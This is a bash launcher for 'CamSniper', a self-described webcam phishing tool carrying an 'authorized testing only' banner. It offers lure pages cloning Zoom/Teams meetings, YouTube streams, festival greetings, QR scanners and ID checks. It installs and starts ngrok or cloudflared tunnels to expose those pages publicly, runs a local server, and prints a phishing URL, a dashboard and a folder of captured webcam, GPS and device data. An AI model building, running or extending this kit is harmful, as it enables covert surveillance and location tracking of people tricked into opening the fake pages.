#!/bin/bash
# ============================================================
#   CamSniper v1.0 - Advanced Webcam Phishing Simulation Tool
#   For authorized penetration testing only.
# ============================================================

TOOL_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8080
SELECTED_TEMPLATE="meeting"
FESTIVAL_NAME=""

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; BLUE='\033[0;34m'; WHITE='\033[1;37m'
BOLD='\033[1m'; RESET='\033[0m'

trap cleanup EXIT INT TERM

cleanup() {
    echo -e "\n${YELLOW}[!] Shutting down CamSniper...${RESET}"
    pkill -f "server.py" 2>/dev/null
    pkill -f "ngrok" 2>/dev/null
    pkill -f "cloudflared" 2>/dev/null
    echo -e "${GREEN}[✓] Cleanup complete.${RESET}"
    exit 0
}

banner() {
    clear
    local C1="[1;38;2;0;255;255m"
    local C2="[1;38;2;0;220;255m"
    local C3="[1;38;2;0;180;255m"
    local C4="[1;38;2;0;140;255m"
    local C5="[1;38;2;30;100;255m"
    local W="[1;38;2;240;248;255m"
    local R_EYE="[1;38;2;255;75;75m"
    local Y_TAG="[1;38;2;255;215;0m"
    local DIM="[38;2;100;130;160m"

    echo -e "${C1}       _▄▄█████▄▄_       ${C1} ██████╗ █████╗ ███╗   ███╗${W}███████╗███╗   ██╗██╗██████╗ ███████╗██████╗ ${RESET}"
    echo -e "${C2}     ▄█▀  ${R_EYE}▄███▄${C2}  ▀█▄     ${C2}██╔════╝██╔══██╗████╗ ████║${W}██╔════╝████╗  ██║██║██╔══██╗██╔════╝██╔══██╗${RESET}"
    echo -e "${C3}    ▐█  ${R_EYE}▐█▀ ${W}◉ ${R_EYE}▀█▌${C3}  █▌    ${C3}██║     ███████║██╔████╔██║${C3}███████╗██╔██╗ ██║██║██████╔╝█████╗  ██████╔╝${RESET}"
    echo -e "${C4}     ▀█▄  ${R_EYE}▀███▀${C4}  ▄█▀     ${C4}██║     ██╔══██║██║╚██╔╝██║${C4}╚════██║██║╚██╗██║██║██╔═══╝ ██╔══╝  ██╔══██╗${RESET}"
    echo -e "${C5}       ▀█████████▀       ${C5}╚██████╗██║  ██║██║ ╚═╝ ██║${C5}███████║██║ ╚████║██║██║     ███████╗██║  ██║${RESET}"
    echo -e "${C5}        ▀▀█████▀▀        ${C5} ╚═════╝╚═╝  ╚═╝╚═╝     ╚═╝${C5}╚══════╝╚═╝  ╚═══╝╚═╝╚═╝     ╚══════╝╚═╝  ╚═╝${RESET}"
    echo ""
    echo -e "${C3}  ╭────────────────────────────────────────────────────────────────────────────────────────────╮${RESET}"
    echo -e "${C3}  │${RESET}  ${W}CamSniper v1.0${RESET}  ${DIM}│${RESET}  ${Y_TAG}Webcam, GPS & Device Telemetry${RESET}  ${DIM}│${RESET}  ${C1}https://github.com/Kali-Prem${RESET}      ${C3}│${RESET}"
    echo -e "${C3}  │${RESET}  ${R_EYE}⚠  FOR AUTHORIZED PENETRATION TESTING & EDUCATIONAL USE ONLY${RESET}                                ${C3}│${RESET}"
    echo -e "${C3}  ╰────────────────────────────────────────────────────────────────────────────────────────────╯${RESET}"
    echo ""
}
check_deps() {
    echo -e "${CYAN}[*] Checking dependencies...${RESET}"
    python3 -c "import flask, flask_socketio, requests, colorama, rich" 2>/dev/null || {
        echo -e "${YELLOW}[!] Installing Python packages...${RESET}"
        pip3 install flask flask-socketio requests colorama rich -q
    }
    echo -e "${GREEN}[✓] Dependencies OK${RESET}\n"
}

select_template() {
    echo -e "${CYAN}╔════════════════════════════════════════╗"
    echo -e "║      SELECT PHISHING TEMPLATE          ║"
    echo -e "╚════════════════════════════════════════╝${RESET}\n"
    echo -e "  ${BOLD}[1]${RESET} 📹 Online Meeting      (Zoom/Teams clone)"
    echo -e "  ${BOLD}[2]${RESET} 📺 Live YouTube TV     (Streaming page)"
    echo -e "  ${BOLD}[3]${RESET} 🎉 Festival Wishes     (Greeting card)"
    echo -e "  ${BOLD}[4]${RESET} 📱 QR Code Scanner     (Camera test page)"
    echo -e "  ${BOLD}[5]${RESET} 🔒 Security Verify     (ID verification)"
    echo -e "  ${BOLD}[6]${RESET} 💬 Video Chat          (Social video chat)\n"
    read -rp "$(echo -e "${YELLOW}[?] Select template [1-6, default=1]: ${RESET}")" tmpl
    case "$tmpl" in
        2) SELECTED_TEMPLATE="youtube"   ;;
        3) SELECTED_TEMPLATE="festival"  ;;
        4) SELECTED_TEMPLATE="qrscanner" ;;
        5) SELECTED_TEMPLATE="security"  ;;
        6) SELECTED_TEMPLATE="videochat" ;;
        *) SELECTED_TEMPLATE="meeting"   ;;
    esac
    echo -e "${GREEN}[✓] Template: ${BOLD}$SELECTED_TEMPLATE${RESET}\n"

    # Ask for festival name if festival template selected
    if [ "$SELECTED_TEMPLATE" = "festival" ]; then
        read -rp "$(echo -e "${YELLOW}[?] Enter festival name (e.g. Diwali, Holi, Eid, Christmas): ${RESET}")" FESTIVAL_NAME
        [ -z "$FESTIVAL_NAME" ] && FESTIVAL_NAME="Festival"
        echo -e "${GREEN}[✓] Festival name set: ${BOLD}$FESTIVAL_NAME${RESET}\n"
    fi
}

detect_platform() {
    local os_raw arch_raw
    os_raw="$(uname -s)"
    arch_raw="$(uname -m)"

    case "$os_raw" in
        Linux*)  DETECTED_OS="linux" ;;
        Darwin*) DETECTED_OS="darwin" ;;
        *)
            echo -e "${RED}[✗] Unsupported OS for auto-install: $os_raw${RESET}"
            return 1
            ;;
    esac

    case "$arch_raw" in
        x86_64|amd64)     DETECTED_ARCH="amd64" ;;
        aarch64|arm64)    DETECTED_ARCH="arm64" ;;
        armv7l|armhf|arm) DETECTED_ARCH="arm" ;;
        i386|i686)        DETECTED_ARCH="386" ;;
        *)
            echo -e "${RED}[✗] Unsupported architecture for auto-install: $arch_raw${RESET}"
            return 1
            ;;
    esac
    return 0
}

download_file() {
    local url="$1" dest="$2"
    if command -v curl &>/dev/null; then
        curl -fsSL "$url" -o "$dest" && return 0
    elif command -v wget &>/dev/null; then
        wget -qO "$dest" "$url" && return 0
    else
        echo -e "${RED}[✗] Neither curl nor wget is installed. Cannot download.${RESET}"
        return 1
    fi
    echo -e "${RED}[✗] Failed to download from $url${RESET}"
    return 1
}

install_binary() {
    local src="$1" name="$2" install_dir
    chmod +x "$src"

    if [ -w "/usr/local/bin" ]; then
        mv "$src" "/usr/local/bin/$name"
        install_dir="/usr/local/bin"
    elif command -v sudo &>/dev/null && sudo mv "$src" "/usr/local/bin/$name" 2>/dev/null; then
        install_dir="/usr/local/bin"
    else
        install_dir="$HOME/.local/bin"
        mkdir -p "$install_dir"
        mv "$src" "$install_dir/$name"
        export PATH="$install_dir:$PATH"
    fi

    if command -v "$name" &>/dev/null; then
        echo -e "${GREEN}[✓] $name installed successfully at ${install_dir}/$name${RESET}"
        return 0
    fi
    echo -e "${RED}[✗] $name installation failed.${RESET}"
    return 1
}

install_ngrok() {
    echo -e "${YELLOW}[!] ngrok not found. Starting automatic ngrok installer...${RESET}"
    detect_platform || return 1

    local ext url tmp_dir
    [ "$DETECTED_OS" = "darwin" ] && ext="zip" || ext="tgz"
    url="https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-${DETECTED_OS}-${DETECTED_ARCH}.${ext}"
    tmp_dir="$(mktemp -d)"

    echo -e "${CYAN}[*] Downloading ngrok ($DETECTED_OS/$DETECTED_ARCH)...${RESET}"
    if ! download_file "$url" "$tmp_dir/ngrok.$ext"; then
        rm -rf "$tmp_dir"
        return 1
    fi

    echo -e "${CYAN}[*] Extracting ngrok...${RESET}"
    if [ "$ext" = "tgz" ]; then
        if ! tar -xzf "$tmp_dir/ngrok.$ext" -C "$tmp_dir"; then
            echo -e "${RED}[✗] Failed to extract ngrok archive.${RESET}"
            rm -rf "$tmp_dir"
            return 1
        fi
    else
        if ! command -v unzip &>/dev/null || ! unzip -qo "$tmp_dir/ngrok.$ext" -d "$tmp_dir"; then
            echo -e "${RED}[✗] Failed to extract ngrok zip (ensure unzip is installed).${RESET}"
            rm -rf "$tmp_dir"
            return 1
        fi
    fi

    install_binary "$tmp_dir/ngrok" "ngrok"
    local rc=$?
    rm -rf "$tmp_dir"
    return $rc
}

install_cloudflared() {
    echo -e "${YELLOW}[!] cloudflared not found. Starting automatic cloudflared installer...${RESET}"
    detect_platform || return 1

    local url tmp_dir
    tmp_dir="$(mktemp -d)"

    if [ "$DETECTED_OS" = "darwin" ]; then
        url="https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-${DETECTED_ARCH}.tgz"
        echo -e "${CYAN}[*] Downloading cloudflared ($DETECTED_OS/$DETECTED_ARCH)...${RESET}"
        if ! download_file "$url" "$tmp_dir/cloudflared.tgz" || ! tar -xzf "$tmp_dir/cloudflared.tgz" -C "$tmp_dir"; then
            echo -e "${RED}[✗] Failed to download/extract cloudflared.${RESET}"
            rm -rf "$tmp_dir"
            return 1
        fi
    else
        url="https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-${DETECTED_ARCH}"
        echo -e "${CYAN}[*] Downloading cloudflared ($DETECTED_OS/$DETECTED_ARCH)...${RESET}"
        if ! download_file "$url" "$tmp_dir/cloudflared"; then
            rm -rf "$tmp_dir"
            return 1
        fi
    fi

    install_binary "$tmp_dir/cloudflared" "cloudflared"
    local rc=$?
    rm -rf "$tmp_dir"
    return $rc
}

has_ngrok_authtoken() {
    [ -n "${NGROK_AUTHTOKEN:-}" ] && return 0
    local cfg
    for cfg in "${XDG_CONFIG_HOME:-$HOME/.config}/ngrok/ngrok.yml" "$HOME/.config/ngrok/ngrok.yml" "$HOME/Library/Application Support/ngrok/ngrok.yml" "$HOME/.ngrok2/ngrok.yml"; do
        if [ -f "$cfg" ] && grep -qE '^\s*authtoken:\s*\S+' "$cfg" 2>/dev/null; then
            return 0
        fi
    done
    return 1
}

start_ngrok() {
    if ! command -v ngrok &>/dev/null; then
        install_ngrok || {
            echo -e "${YELLOW}[!] Install ngrok manually from: https://ngrok.com/download${RESET}"
            TUNNEL_URL="http://localhost:$PORT"
            return
        }
    fi

    echo -e "${CYAN}[*] Checking ngrok authentication...${RESET}"

    # Check if ngrok is authenticated
    if ! ngrok config check &>/dev/null 2>&1 || ! has_ngrok_authtoken; then
        echo -e "${RED}[✗] ngrok is NOT authenticated!${RESET}"
        echo ""
        echo -e "${YELLOW}╔══════════════════════════════════════════╗"
        echo -e "║  NGROK AUTHTOKEN REQUIRED                ║"
        echo -e "╚══════════════════════════════════════════╝${RESET}"
        echo ""
        echo -e "To create public tunnels, ngrok needs a free authtoken:"
        echo -e "  1. ${CYAN}https://dashboard.ngrok.com/get-started/setup${RESET}"
        echo -e "  2. Copy your authtoken from the dashboard"
        echo ""
        read -rp "$(echo -e "${YELLOW}[?] Paste your ngrok authtoken (or press Enter to skip): ${RESET}")" ngrok_token
        if [ -n "$ngrok_token" ] && ngrok config add-authtoken "$ngrok_token" &>/dev/null; then
            echo -e "${GREEN}[✓] ngrok authtoken configured successfully!${RESET}"
        else
            [ -n "$ngrok_token" ] && echo -e "${RED}[✗] Failed to configure ngrok authtoken.${RESET}"
            echo -e "${RED}[!] Without auth token, ngrok cannot create public URLs.${RESET}"
            echo -e "${YELLOW}[!] Falling back to localhost URL...${RESET}"
            echo ""
            echo -e "${YELLOW}[!] Note: Camera & location will NOT work on mobile via localhost.${RESET}"
            echo -e "${YELLOW}[!]       For mobile testing, you MUST authenticate ngrok first.${RESET}"
            echo ""
            TUNNEL_URL="http://localhost:$PORT"
            return
        fi
    fi

    echo -e "${GREEN}[✓] ngrok authenticated${RESET}"

    # Free port 4040 (ngrok API) in case it's in use
    pkill -f ngrok 2>/dev/null; sleep 1
    fuser -k 4040/tcp 2>/dev/null; sleep 1

    echo -e "${CYAN}[*] Starting ngrok tunnel on port $PORT...${RESET}"
    ngrok http $PORT --log=stdout > /tmp/camsniper_ngrok.log 2>&1 &

    # Wait for ngrok to start and poll for tunnel URL (max 6 seconds = 3 attempts)
    TUNNEL_URL=""
    for i in $(seq 1 3); do
        sleep 2
        TUNNEL_URL=$(curl -s http://localhost:4040/api/tunnels 2>/dev/null | python3 -c "
import sys,json
try:
    d=json.load(sys.stdin); t=d.get('tunnels',[])
    https=[x for x in t if x.get('proto')=='https']
    print((https or t)[0]['public_url'] if (https or t) else '')
except: print('')
" 2>/dev/null)
        if [ -n "$TUNNEL_URL" ]; then
            break
        fi
        echo -e "${YELLOW}[!] Waiting for ngrok tunnel... ($i/3)${RESET}"
    done

    [ -z "$TUNNEL_URL" ] && {
        echo -e "${RED}[✗] ngrok tunnel failed to start${RESET}"
        echo -e "${YELLOW}[!] Recent log:${RESET}"
        tail -5 /tmp/camsniper_ngrok.log 2>/dev/null
        echo ""
        echo -e "${RED}[!] Possible causes:${RESET}"
        echo -e "    • ngrok free tier limit reached"
        echo -e "    • Port 4040 blocked by firewall"
        echo -e "    • ngrok service temporarily unavailable"
        echo -e "${RED}[!] Falling back to localhost URL...${RESET}"
        TUNNEL_URL="http://localhost:$PORT"
    }
    echo -e "${GREEN}[✓] Ngrok: ${BOLD}$TUNNEL_URL${RESET}"
}

start_cloudflared() {
    if ! command -v cloudflared &>/dev/null; then
        install_cloudflared || {
            echo -e "${YELLOW}[!] Install cloudflared manually from: https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/downloads/${RESET}"
            TUNNEL_URL="http://localhost:$PORT"
            return
        }
    fi

    pkill -f cloudflared 2>/dev/null; sleep 1
    : > /tmp/camsniper_cf.log

    echo -e "${CYAN}[*] Starting cloudflared tunnel on port $PORT...${RESET}"
    cloudflared tunnel --no-autoupdate --url "http://127.0.0.1:$PORT" > /tmp/camsniper_cf.log 2>&1 &

    TUNNEL_URL=""
    for i in $(seq 1 15); do
        sleep 1
        TUNNEL_URL=$(grep -oE 'https://[a-zA-Z0-9-]+\.trycloudflare\.com' /tmp/camsniper_cf.log 2>/dev/null | head -1)
        if [ -n "$TUNNEL_URL" ]; then
            break
        fi
        if [ $((i % 3)) -eq 0 ]; then
            echo -e "${YELLOW}[!] Waiting for cloudflared tunnel... ($i/15)${RESET}"
        fi
    done

    if [ -z "$TUNNEL_URL" ]; then
        echo -e "${RED}[✗] cloudflared tunnel failed to start${RESET}"
        echo -e "${YELLOW}[!] Recent log:${RESET}"
        tail -5 /tmp/camsniper_cf.log 2>/dev/null
        echo -e "${RED}[!] Falling back to localhost URL...${RESET}"
        TUNNEL_URL="http://localhost:$PORT"
    else
        echo -e "${GREEN}[✓] Cloudflare: ${BOLD}$TUNNEL_URL${RESET}"
    fi
}

select_tunnel() {
    echo -e "${CYAN}╔═══════════════════════════════════════╗"
    echo -e "║         SELECT TUNNEL METHOD           ║"
    echo -e "╚═══════════════════════════════════════╝${RESET}\n"
    echo -e "  ${BOLD}[1]${RESET} 🌐 Ngrok               (Recommended)"
    echo -e "  ${BOLD}[2]${RESET} ☁️  Cloudflared         (Cloudflare)"
    echo -e "  ${BOLD}[3]${RESET} 🔗 LAN only            (No tunnel)\n"
    read -rp "$(echo -e "${YELLOW}[?] Select tunnel [1-3, default=1]: ${RESET}")" tc
    case "$tc" in
        2) start_cloudflared ;;
        3) TUNNEL_URL="http://$(hostname -I | awk '{print $1}'):$PORT" ;;
        *) start_ngrok ;;
    esac
    echo ""
}

start_server() {
    echo -e "${CYAN}[*] Starting Flask server on port $PORT...${RESET}"
    cd "$TOOL_DIR"
    python3 server.py --port "$PORT" --template "$SELECTED_TEMPLATE" &
    sleep 2
    echo -e "${GREEN}[✓] Server started${RESET}\n"
}

show_info() {
    echo -e "${CYAN}╔══════════════════════════════════════════════════════╗"
    echo -e "║               CAMSNIPER READY                        ║"
    echo -e "╚══════════════════════════════════════════════════════╝${RESET}"
    echo ""

    # Build URL with festival name parameter
    if [ "$SELECTED_TEMPLATE" = "festival" ] && [ -n "$FESTIVAL_NAME" ]; then
        PHISH_URL="${TUNNEL_URL}/${SELECTED_TEMPLATE}?fes_name=${FESTIVAL_NAME}"
    else
        PHISH_URL="${TUNNEL_URL}/${SELECTED_TEMPLATE}"
    fi

    echo -e "  ${GREEN}📡 Phishing URL  : ${BOLD}${PHISH_URL}${RESET}"
    echo -e "  ${YELLOW}🖥️  Dashboard     : ${BOLD}http://localhost:${PORT}/dashboard${RESET}"
    echo -e "  ${BLUE}📂 Captures      : ${BOLD}${TOOL_DIR}/captures/${RESET}"
    echo ""
    echo -e "${RED}  ⚠️  FOR AUTHORIZED PENETRATION TESTING ONLY${RESET}"
    echo ""
    echo -e "${WHITE}  Press Ctrl+C to stop${RESET}\n"
    python3 monitor.py "$TOOL_DIR"
}

banner
check_deps
select_template
select_tunnel
start_server
show_info
